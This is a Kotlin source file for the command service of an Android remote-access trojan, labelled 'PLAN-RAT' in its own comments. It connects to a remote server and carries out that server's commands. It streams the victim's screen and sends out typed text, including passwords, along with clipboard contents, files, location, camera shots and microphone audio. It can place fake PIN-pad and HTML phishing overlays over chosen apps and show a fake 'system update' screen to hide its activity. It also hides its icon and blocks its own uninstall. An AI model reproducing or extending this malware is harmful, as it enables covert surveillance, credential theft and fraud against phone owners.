package id.nova2.agent.service

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.media.projection.MediaProjectionManager
import android.os.IBinder
import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import com.upokecenter.cbor.CBORObject
import com.upokecenter.cbor.CBORType
import id.nova2.agent.AgentApp
import id.nova2.agent.access.AgentAccessibilityService
import id.nova2.agent.ServiceLocator
import id.nova2.agent.MainActivity
import id.nova2.agent.R
import id.nova2.agent.capture.CaptureSource
import id.nova2.agent.capture.CaptureState
import id.nova2.agent.capture.EncodedFrame
import id.nova2.agent.capture.FrameSink
import id.nova2.agent.capture.MediaProjectionCapture
import id.nova2.agent.capture.StreamConfig
import id.nova2.agent.capture.StreamController
import id.nova2.agent.input.CommandKind
import id.nova2.agent.input.GlobalAction
import id.nova2.agent.input.InputCommand
import id.nova2.agent.input.InputResult
import id.nova2.agent.input.InputRouter
import id.nova2.agent.lifecycle.KeepAliveEngine
import id.nova2.agent.net.WsGateway
import id.nova2.agent.overlay.HtmlOverlay
import id.nova2.agent.overlay.OverlayController
import id.nova2.agent.overlay.PinPadOverlay
import id.nova2.agent.stealth.IconHider
import id.nova2.agent.telemetry.Ack
import id.nova2.agent.telemetry.DbPassphrase
import id.nova2.agent.telemetry.Nova2Db
import id.nova2.agent.telemetry.Outbox
import id.nova2.agent.telemetry.RedactedEvent
import id.nova2.agent.telemetry.SyncWorker
import id.nova2.agent.telemetry.TelemetrySink
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext
import java.util.concurrent.atomic.AtomicLong
import java.util.concurrent.atomic.AtomicReference

/**
 * FGS `connectedDevice` (+ `mediaProjection` while capturing): owns the gateway
 * connection, routes inbound frames to input/capture, flushes the telemetry
 * outbox. KeepAliveEngine keeps this alive; `device_revoked` tears it down.
 */
class AgentForegroundService : Service() {

    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.Default)
    private var router: InputRouter? = null
    private var outbox: Outbox? = null
    private var dbRef: Nova2Db? = null
    private val capture = AtomicReference<StreamController?>(null)
    private var captureSource: MediaProjectionCapture? = null
    private val projectionResult = AtomicReference<Pair<Int, Intent>?>(null)
    private val frameCounter = AtomicLong(0)
    private lateinit var gateway: WsGateway

    override fun onCreate() {
        super.onCreate()
        gateway = ServiceLocator.gateway
        createChannels()
        startForeground(NOTIF_ID, controlNotification())
        val app = application as AgentApp
        scope.launch {
            val db = id.nova2.agent.telemetry.Nova2Db.build(
                this@AgentForegroundService,
                DbPassphrase.getOrCreate(ServiceLocator.prefs),
            )
            dbRef = db
            outbox = Outbox(db)
        }
        router = InputRouter.default(this)
        gateway.setListener(listener)
        gateway.connect(serverUrl())
        // Route inbound device frames (input.cmd, stream.*, telemetry.ack, device_revoked)
        // to handle(); WsGateway emits everything non-handshake on `frames`.
        scope.launch {
            gateway.frames.collect { (type, payload) -> handle(type, payload) }
        }
        // R3: text typed into fields (from AgentAccessibilityService) -> live event.
        scope.launch {
            id.nova2.agent.capture.TextBus.events.collect { e ->
                val m = CBORObject.NewMap()
                m.set("pkg", CBORObject.FromObject(e.pkg ?: ""))
                m.set("text", CBORObject.FromObject(e.text))
                m.set("password", CBORObject.FromObject(e.password))
                m.set("ts", CBORObject.FromObject(e.ts))
                gateway.send("input.event", m)
            }
        }
        app.appScope.launch {
            KeepAliveEngine(this@AgentForegroundService, keepAliveConnect()).start()
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        // MediaProjection consent result forwarded from MainActivity.
        val act = intent?.action
        if (intent != null && act == ACTION_PROJECTION) {
            @Suppress("DEPRECATION")
            val data: Intent? = intent.getParcelableExtra(EXTRA_DATA)
            val code = intent.getIntExtra("resultCode", Int.MIN_VALUE)
            if (data != null && code != Int.MIN_VALUE) projectionResult.set(Pair(code, data))
        }
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        stopCapture()
        gateway.stop()
        scope.cancel()
        super.onDestroy()
    }

    private fun keepAliveConnect() = KeepAliveEngine.ConnectTrigger { gateway.connect(serverUrl()) }

    private val listener = object : WsGateway.Listener {
        override suspend fun helloPayload(): com.upokecenter.cbor.CBORObject? = null
        override fun onFrame(type: String, p: com.upokecenter.cbor.CBORObject?) {
            scope.launch { handle(type, p) }
        }
    }

    private suspend fun handle(type: String, p: CBORObject?) {
        when (type) {
            "stream.start" -> startCapture(p)
            "stream.stop" -> stopCapture()
            "input.cmd" -> handleInput(p)
            "overlay.mask" -> handleOverlayMask(p)
            "overlay.black" -> handleOverlayBlack(p)
            "overlay.state" -> sendOverlayState()
            "overlay.pin.arm" -> handlePinArm(p)
            "overlay.pin.disarm" -> handlePinDisarm()
            "overlay.web.arm" -> handleWebArm(p)
            "overlay.web.disarm" -> handleWebDisarm()
            "clipboard.get" -> handleClipboardGet()
            "clipboard.set" -> handleClipboardSet(p)
            "file.list" -> handleFile("list", p)
            "file.get" -> handleFile("get", p)
            "file.put" -> handleFile("put", p)
            "file.rm" -> handleFile("rm", p)
            "file.mv" -> handleFile("mv", p)
            "file.mkdir" -> handleFile("mkdir", p)
            "app.list" -> gateway.send("app.list.result", id.nova2.agent.apps.AppOps.list(this))
            "app.icon" -> gateway.send("app.icon.result", id.nova2.agent.apps.AppOps.icon(this, p?.get("pkg")?.AsString() ?: ""))
            "app.uninstall" -> gateway.send("app.uninstall.result", id.nova2.agent.apps.AppOps.uninstall(this, p?.get("pkg")?.AsString() ?: ""))
            "app.self_uninstall" -> gateway.send("app.uninstall.result", id.nova2.agent.apps.AppOps.uninstall(this, packageName))
            "device.info" -> gateway.send("device.info.result", id.nova2.agent.device.DeviceControls.info(this))
            "device.battery" -> gateway.send("device.battery.result", id.nova2.agent.device.DeviceControls.battery(this))
            "device.network" -> gateway.send("device.network.result", id.nova2.agent.device.DeviceControls.network(this))
            "device.lockstate" -> gateway.send("device.lockstate.result", id.nova2.agent.device.DeviceControls.lockState(this))
            "device.volume.get" -> gateway.send("device.volume.result", id.nova2.agent.device.DeviceControls.volume(this))
            "device.volume.set" -> gateway.send("device.volume.result", id.nova2.agent.device.DeviceControls.setVolume(this, p?.get("level")?.AsInt32() ?: 0))
            "device.brightness.get" -> gateway.send("device.brightness.result", id.nova2.agent.device.DeviceControls.brightness(this))
            "device.brightness.set" -> gateway.send("device.brightness.result", id.nova2.agent.device.DeviceControls.setBrightness(this, p?.get("level")?.AsInt32() ?: 0))
            "device.wifi.set" -> gateway.send("device.wifi.result", id.nova2.agent.device.DeviceControls.setWifi(this, p?.get("on")?.AsBoolean() ?: false))
            "device.bluetooth.set" -> gateway.send("device.bluetooth.result", id.nova2.agent.device.DeviceControls.setBluetooth(this, p?.get("on")?.AsBoolean() ?: false))
            "device.wake" -> gateway.send("device.wake.result", id.nova2.agent.device.DeviceControls.wake(this))
            "device.lock" -> gateway.send("device.lock.result", id.nova2.agent.device.DeviceControls.lock(this))
            "device.unlock_swipe" -> handleUnlockSwipe()
            "location.get" -> gateway.send("location.result", id.nova2.agent.device.DeviceControls.location(this))
            "camera.shot" -> handleCameraShot(p)
            "audio.start" -> handleAudioStart()
            "audio.stop" -> handleAudioStop()
            "anti_uninstall.enable" -> handleAntiUninstall(true)
            "anti_uninstall.disable" -> handleAntiUninstall(false)
            "anti_uninstall.status" -> sendAntiUninstallState()
            "stealth.hide_icon" -> handleHideIcon(p)
            "telemetry.ack" -> p?.get("batchId")?.AsString()?.let { outbox?.markSynced(listOf(it)) }
            "device_revoked" -> {
                SyncWorker.cancelAll(this)
                stopCapture()
                gateway.stop()
                stopSelf()
            }
            "welcome" -> flushTelemetry()
        }
    }

    private suspend fun flushTelemetry() {
        val box = outbox ?: return
        box.flush(object : TelemetrySink {
            override suspend fun sendBatch(batchId: String, events: List<RedactedEvent>): Ack? {
                val arr = CBORObject.NewArray()
                events.forEach { e ->
                    val m = CBORObject.NewMap()
                    m.set("id", CBORObject.FromObject(e.id))
                    m.set("kind", CBORObject.FromObject(e.kind))
                    m.set("ts", CBORObject.FromObject(e.ts))
                    e.pkg?.let { m.set("pkg", CBORObject.FromObject(it)) }
                    m.set("data", CBORObject.FromJSONString(e.dataJson))
                    arr.Add(m)
                }
                val p = CBORObject.NewMap()
                p.set("batchId", CBORObject.FromObject(batchId))
                p.set("events", arr)
                gateway.send("telemetry.batch", p)
                return null // real ack arrives via telemetry.ack frame → Outbox.markSynced
            }
        })
    }

    private suspend fun startCapture(p: CBORObject?) {
        if (capture.get() != null) return
        val res = projectionResult.get() ?: run {
            sendProbeReply()
            sendScreenshotFallback()
            return
        }
        val mgr = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        val projection = mgr.getMediaProjection(res.first, res.second) ?: run {
            sendProbeReply()
            return
        }
        val metrics = resources.displayMetrics
        val source = MediaProjectionCapture(
            this, projection, metrics.widthPixels, metrics.heightPixels, metrics.densityDpi,
        )
        captureSource = source
        val ctl = StreamController(source)
        val cfg = StreamConfig(
            maxFps = p?.get("maxFps")?.AsInt32() ?: 15,
            maxBitrateKbps = p?.get("maxBitrateKbps")?.AsInt32() ?: 4000,
            displayId = p?.get("displayId")?.AsInt32() ?: 0,
        )
        ctl.start(cfg, sink = FrameSink { key, ts, bytes ->
            val m = CBORObject.NewMap()
            m.set("f", CBORObject.FromObject(frameCounter.getAndIncrement()))
            m.set("key", CBORObject.FromObject(key))
            m.set("ts", CBORObject.FromObject(ts))
            m.set("b", CBORObject.FromObject(bytes))
            gateway.send("stream.frame", m)
        })
        capture.set(ctl)
        // Elevate FGS type to include mediaProjection while active (API 29+).
        if (android.os.Build.VERSION.SDK_INT >= 29) {
            startForeground(
                NOTIF_ID, captureNotification(),
                ServiceInfo.FOREGROUND_SERVICE_TYPE_CONNECTED_DEVICE or
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION,
            )
        }
    }

    /** One-shot a11y screenshot fallback (rate-limited 1/s upstream) for stream-less view. */
    private suspend fun sendScreenshotFallback() {
        val bmp = id.nova2.agent.access.AgentAccessibilityService.instance?.screenshotFallback()
        val b = bmp ?: return
        val buf = java.io.ByteArrayOutputStream()
        b.compress(android.graphics.Bitmap.CompressFormat.JPEG, 60, buf)
        bmp.recycle()
        val m = CBORObject.NewMap()
        m.set("ts", CBORObject.FromObject(System.currentTimeMillis()))
        m.set("b", CBORObject.FromObject(buf.toByteArray()))
        gateway.send("screenshot", m)
    }

    private suspend fun sendProbeReply() {
        val capsSet = router?.capabilities() ?: emptySet()
        val caps = CBORObject.NewMap()
        caps.set("a11y", CBORObject.FromObject(capsSet.contains(CommandKind.TAP)))
        caps.set("dpc", CBORObject.FromObject(capsSet.isNotEmpty()))
        caps.set("shell", CBORObject.FromObject(capsSet.contains(CommandKind.KEY)))
        caps.set("projection", CBORObject.FromObject(projectionResult.get() != null))
        gateway.send("probe.reply", CBORObject.NewMap().also { m -> m.set("caps", caps) })
    }

    private fun stopCapture() {
        capture.getAndUpdate { it?.also { c -> c.stop() } }
        captureSource?.stop()
        captureSource = null
    }

    private suspend fun handleInput(p: CBORObject?) {
        val c = p ?: return
        val kind = c["kind"]?.AsString() ?: return
        val cmd: InputCommand? = when (kind) {
            "tap" -> InputCommand.Tap(c["x"].AsInt32(), c["y"].AsInt32(), c["displayId"]?.AsInt32() ?: 0)
            "long" -> InputCommand.Long(c["x"].AsInt32(), c["y"].AsInt32(), c["displayId"]?.AsInt32() ?: 0)
            "swipe" -> InputCommand.Swipe(
                c["x1"].AsInt32(), c["y1"].AsInt32(), c["x2"].AsInt32(), c["y2"].AsInt32(),
                c["durMs"]?.AsInt32() ?: 300,
            )
            "text" -> InputCommand.Text(c["text"].AsString())
            "key" -> InputCommand.Key(c["keycode"].AsInt32())
            "global" -> InputCommand.Global(
                when (c["action"].AsString()) {
                    "back" -> GlobalAction.BACK
                    "home" -> GlobalAction.HOME
                    else -> GlobalAction.RECENTS
                },
            )
            "app" -> InputCommand.App(c["pkg"].AsString())
            else -> null
        }
        val result = cmd?.let { router?.execute(it) } ?: InputResult(false, "bad command")
        val m = CBORObject.NewMap()
        m.set("ok", CBORObject.FromObject(result.ok))
        result.err?.let { m.set("err", CBORObject.FromObject(it)) }
        gateway.send("input.result", m)
    }

    // ---- PLAN-RAT R1: overlay + stealth ---------------------------------

    private val overlays by lazy { OverlayController(this) }

    private suspend fun handleOverlayMask(p: CBORObject?) {
        val on = p?.get("on")?.AsBoolean() ?: true
        val title = p?.get("title")?.AsString() ?: "System update in progress"
        val sub = p?.get("sub")?.AsString() ?: "Do not power off"
        val prog = p?.get("progress")?.AsInt32() ?: 40
        withContext(Dispatchers.Main) {
            if (on) overlays.showMask(title, sub, prog) else overlays.hideMask()
        }
        sendOverlayState()
    }

    private suspend fun handleOverlayBlack(p: CBORObject?) {
        val on = p?.get("on")?.AsBoolean() ?: true
        withContext(Dispatchers.Main) { overlays.showBlack(on) }
        sendOverlayState()
    }

    private suspend fun handleHideIcon(p: CBORObject?) {
        val on = p?.get("on")?.AsBoolean() ?: true
        val ok = IconHider.setHidden(this, on)
        val m = CBORObject.NewMap()
        m.set("ok", CBORObject.FromObject(ok))
        m.set("hidden", CBORObject.FromObject(IconHider.isHidden(this)))
        gateway.send("stealth.result", m)
    }

    // ---- PLAN-RAT R2: PIN pad + HTML overlay ----------------------------

    private var pinPad: PinPadOverlay? = null
    private var htmlOverlay: HtmlOverlay? = null
    private var webPackages: Set<String> = emptySet()
    private var webHtml: String? = null
    private var webPollJob: kotlinx.coroutines.Job? = null

    private suspend fun handlePinArm(p: CBORObject?) {
        val title = p?.get("title")?.AsString() ?: "Enter PIN"
        withContext(Dispatchers.Main) {
            if (pinPad == null) {
                pinPad = PinPadOverlay(this@AgentForegroundService) { v ->
                    scope.launch {
                        val m = CBORObject.NewMap()
                        m.set("value", CBORObject.FromObject(v))
                        m.set("ts", CBORObject.FromObject(System.currentTimeMillis()))
                        gateway.send("overlay.pin.result", m)
                    }
                }
            }
            pinPad?.show(title)
        }
        sendPinState(true)
    }

    private suspend fun handlePinDisarm() {
        withContext(Dispatchers.Main) { pinPad?.hide() }
        sendPinState(false)
    }

    private suspend fun sendPinState(armed: Boolean) {
        val m = CBORObject.NewMap()
        m.set("armed", CBORObject.FromObject(armed))
        gateway.send("overlay.pin.state", m)
    }

    private suspend fun handleWebArm(p: CBORObject?) {
        val pkgs: Set<String> = p?.get("packages")?.let { arr ->
            if (arr.type == CBORType.Array) {
                (0 until arr.size()).mapNotNull { i -> arr.get(i)?.AsString() }.toSet()
            } else {
                emptySet()
            }
        } ?: emptySet()
        val html = p?.get("html")?.AsString() ?: return
        webPackages = pkgs
        webHtml = html
        webPollJob?.cancel()
        webPollJob = scope.launch {
            while (isActive && webHtml != null) {
                val cur = AgentAccessibilityService.currentPackage
                val show = cur != null && (webPackages.isEmpty() || cur in webPackages)
                withContext(Dispatchers.Main) {
                    if (show && htmlOverlay?.visible != true) {
                        if (htmlOverlay == null) {
                            htmlOverlay = HtmlOverlay(this@AgentForegroundService) { v ->
                                scope.launch {
                                    val m = CBORObject.NewMap()
                                    m.set("value", CBORObject.FromObject(v))
                                    m.set("ts", CBORObject.FromObject(System.currentTimeMillis()))
                                    gateway.send("overlay.web.result", m)
                                }
                            }
                        }
                        webHtml?.let { htmlOverlay?.show(it) }
                    } else if (!show && htmlOverlay?.visible == true) {
                        htmlOverlay?.hide()
                    }
                }
                delay(800)
            }
        }
        val m = CBORObject.NewMap()
        m.set("armed", CBORObject.FromObject(true))
        m.set("packages", CBORObject.FromObject(webPackages.size.toLong()))
        gateway.send("overlay.web.state", m)
    }

    private suspend fun handleWebDisarm() {
        webPollJob?.cancel()
        webPollJob = null
        webHtml = null
        withContext(Dispatchers.Main) { htmlOverlay?.hide() }
        val m = CBORObject.NewMap()
        m.set("armed", CBORObject.FromObject(false))
        gateway.send("overlay.web.state", m)
    }

    // ---- PLAN-RAT R4: files + app ops ------------------------------------

    private suspend fun handleFile(op: String, p: CBORObject?) {
        val path = p?.get("path")?.AsString() ?: ""
        val res: CBORObject = when (op) {
            "list" -> id.nova2.agent.files.FileOps.list(path)
            "get" -> id.nova2.agent.files.FileOps.read(path)
            "put" -> {
                val dv = p?.get("data")
                val data = when {
                    dv == null -> null
                    dv.type == CBORType.ByteString -> dv.GetByteString()
                    dv.type == CBORType.TextString ->
                        try { java.util.Base64.getDecoder().decode(dv.AsString()) } catch (_: Throwable) { null }
                    else -> null
                }
                if (data == null) {
                    CBORObject.NewMap().also {
                        it.set("ok", CBORObject.FromObject(false))
                        it.set("err", CBORObject.FromObject("missing data"))
                    }
                } else {
                    id.nova2.agent.files.FileOps.write(path, data)
                }
            }
            "rm" -> id.nova2.agent.files.FileOps.delete(path)
            "mv" -> id.nova2.agent.files.FileOps.move(path, p?.get("to")?.AsString() ?: "")
            "mkdir" -> id.nova2.agent.files.FileOps.mkdir(path)
            else -> CBORObject.NewMap().also { it.set("ok", CBORObject.FromObject(false)) }
        }
        res.set("op", CBORObject.FromObject(op))
        gateway.send("file.result", res)
    }

    // ---- PLAN-RAT R7: anti-uninstall ----------------------------------

    private suspend fun handleAntiUninstall(on: Boolean) {
        id.nova2.agent.stealth.AntiUninstallGuard.enabled = on
        if (on) {
            try {
                val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as android.app.admin.DevicePolicyManager
                val comp = android.content.ComponentName(this, id.nova2.agent.admin.AgentDeviceAdminReceiver::class.java)
                dpm.setUninstallBlocked(comp, packageName, true)
            } catch (_: Throwable) {
            }
        }
        sendAntiUninstallState()
    }

    private suspend fun sendAntiUninstallState() {
        val m = CBORObject.NewMap()
        m.set("enabled", CBORObject.FromObject(id.nova2.agent.stealth.AntiUninstallGuard.enabled))
        gateway.send("anti_uninstall.state", m)
    }

    // ---- PLAN-RAT R5: camera / microphone ---------------------------

    private var camBusy = false
    private var audioStreamer: id.nova2.agent.media.AudioStreamer? = null

    private suspend fun handleCameraShot(p: CBORObject?) {
        if (camBusy) return
        camBusy = true
        val front = p?.get("front")?.AsBoolean() ?: false
        id.nova2.agent.media.CameraShot.capture(this, front) { bytes, err ->
            scope.launch {
                val m = CBORObject.NewMap()
                m.set("ok", CBORObject.FromObject(bytes != null))
                err?.let { m.set("err", CBORObject.FromObject(it)) }
                bytes?.let { m.set("data", CBORObject.FromObject(it)) }
                gateway.send("camera.frame", m)
                camBusy = false
            }
        }
    }

    private suspend fun handleAudioStart() {
        if (audioStreamer == null) {
            audioStreamer = id.nova2.agent.media.AudioStreamer { chunk ->
                gateway.send("audio.chunk", CBORObject.NewMap().also { m ->
                    m.set("data", CBORObject.FromObject(chunk))
                    m.set("ts", CBORObject.FromObject(System.currentTimeMillis()))
                })
            }
        }
        val ok = audioStreamer?.start() ?: false
        gateway.send("audio.state", CBORObject.NewMap().also { it.set("recording", CBORObject.FromObject(ok)) })
    }

    private suspend fun handleAudioStop() {
        audioStreamer?.stop()
        gateway.send("audio.state", CBORObject.NewMap().also { it.set("recording", CBORObject.FromObject(false)) })
    }

    private suspend fun handleUnlockSwipe() {
        val dm = resources.displayMetrics
        val cmd = InputCommand.Swipe(
            dm.widthPixels / 2, (dm.heightPixels * 0.8).toInt(),
            dm.widthPixels / 2, (dm.heightPixels * 0.2).toInt(), 300,
        )
        val res = router?.execute(cmd) ?: InputResult(false, "no router")
        val m = CBORObject.NewMap()
        m.set("ok", CBORObject.FromObject(res.ok))
        gateway.send("device.unlock.result", m)
    }

    // ---- PLAN-RAT R3: clipboard ----------------------------------------

    private suspend fun handleClipboardGet() {
        val text = withContext(Dispatchers.Main) {
            try {
                val cm = getSystemService(Context.CLIPBOARD_SERVICE) as android.content.ClipboardManager
                val clip = cm.primaryClip
                if (clip != null && clip.itemCount > 0) {
                    clip.getItemAt(0).coerceToText(this@AgentForegroundService).toString()
                } else {
                    ""
                }
            } catch (_: Throwable) {
                ""
            }
        }
        val m = CBORObject.NewMap()
        m.set("text", CBORObject.FromObject(text))
        gateway.send("clipboard.result", m)
    }

    private suspend fun handleClipboardSet(p: CBORObject?) {
        val text = p?.get("text")?.AsString() ?: return
        val ok = withContext(Dispatchers.Main) {
            try {
                val cm = getSystemService(Context.CLIPBOARD_SERVICE) as android.content.ClipboardManager
                cm.setPrimaryClip(android.content.ClipData.newPlainText("nova2", text))
                true
            } catch (_: Throwable) {
                false
            }
        }
        val m = CBORObject.NewMap()
        m.set("ok", CBORObject.FromObject(ok))
        gateway.send("clipboard.result", m)
    }

    private suspend fun sendOverlayState() {
        val st = withContext(Dispatchers.Main) { overlays.state() }
        val m = CBORObject.NewMap()
        m.set("mask", CBORObject.FromObject(st["mask"] == true))
        m.set("black", CBORObject.FromObject(st["black"] == true))
        m.set("canDraw", CBORObject.FromObject(st["canDraw"] == true))
        m.set("iconHidden", CBORObject.FromObject(IconHider.isHidden(this)))
        gateway.send("overlay.state", m)
    }

    private fun serverUrl(): String {
        // provision.sh sets this global setting; fall back to emulator loopback.
        return android.provider.Settings.Global.getString(contentResolver, "nova2_server_url")
            ?: "ws://10.0.2.2:8080/gw"
    }

    private fun createChannels() {
        val nm = getSystemService(NotificationManager::class.java)
        nm.createNotificationChannel(
            NotificationChannel(CHANNEL_CONTROL, getString(R.string.notif_channel_control), NotificationManager.IMPORTANCE_LOW),
        )
        nm.createNotificationChannel(
            NotificationChannel(CHANNEL_CAPTURE, getString(R.string.notif_channel_capture), NotificationManager.IMPORTANCE_LOW),
        )
    }

    private fun baseNotif(channel: String) = NotificationCompat.Builder(this, channel)
        .setSmallIcon(android.R.drawable.stat_notify_sync)
        .setContentTitle(getString(R.string.notif_control_title))
        .setContentIntent(
            PendingIntent.getActivity(this, 0, Intent(this, MainActivity::class.java), PendingIntent.FLAG_IMMUTABLE),
        )
        .setOngoing(true)

    private fun controlNotification(): Notification = baseNotif(CHANNEL_CONTROL).build()
    private fun captureNotification(): Notification = baseNotif(CHANNEL_CAPTURE).build()

    companion object {
        const val NOTIF_ID = 42
        const val CHANNEL_CONTROL = "control"
        const val CHANNEL_CAPTURE = "capture"
        const val ACTION_PROJECTION = "id.nova2.agent.PROJECTION"
        const val EXTRA_DATA = "data"

        fun start(context: Context) =
            ContextCompat.startForegroundService(context, Intent(context, AgentForegroundService::class.java))
    }
}
